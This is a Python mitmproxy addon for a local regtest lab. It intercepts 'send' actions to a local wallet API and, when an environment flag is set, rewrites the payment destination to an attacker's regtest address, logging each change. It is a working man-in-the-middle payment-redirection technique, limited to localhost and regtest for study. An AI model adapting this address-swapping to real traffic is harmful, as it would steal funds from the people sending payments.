"""Local regtest HTTP experiment. Never logs authentication headers or private keys."""
import json
import logging
import os
from mitmproxy import http

ENABLED = os.environ.get('LAB_ATTACK_ENABLED', '0') == '1'
ATTACKER_ADDRESS = os.environ.get('LAB_ATTACKER_ADDRESS', '')
SOURCE_NODE = os.environ.get('LAB_ATTACK_FROM', 'A')
if ENABLED and not ATTACKER_ADDRESS.startswith('bcrt1'):
    raise RuntimeError('Set LAB_ATTACKER_ADDRESS to your regtest C receiving address.')


def request(flow: http.HTTPFlow):
    if flow.request.method != 'POST' or flow.request.path.split('?')[0] != '/api/actions':
        return
    if flow.request.host not in ('127.0.0.1', 'localhost'):
        return
    try:
        payload = json.loads(flow.request.get_text())
    except (ValueError, UnicodeDecodeError):
        return
    if not isinstance(payload, dict) or payload.get('action') != 'send' or payload.get('node') != SOURCE_NODE:
        return
    original = payload.get('to')
    changed = ENABLED and original != ATTACKER_ADDRESS
    flow.metadata['http_lab'] = {
        'mode': 'attack' if ENABLED else 'observe',
        'from': payload.get('node'), 'original_to': original,
        'forwarded_to': ATTACKER_ADDRESS if changed else original,
        'amount': payload.get('amount'), 'mutated': changed,
    }
    if changed:
        payload['to'] = ATTACKER_ADDRESS
        flow.request.set_text(json.dumps(payload))
    logging.warning('[HTTP-LAB] %s', json.dumps(flow.metadata['http_lab'], ensure_ascii=False))


def response(flow: http.HTTPFlow):
    if 'http_lab' in flow.metadata:
        logging.warning('[HTTP-LAB] API response=%s (202 means job accepted, not payment completed)', flow.response.status_code)
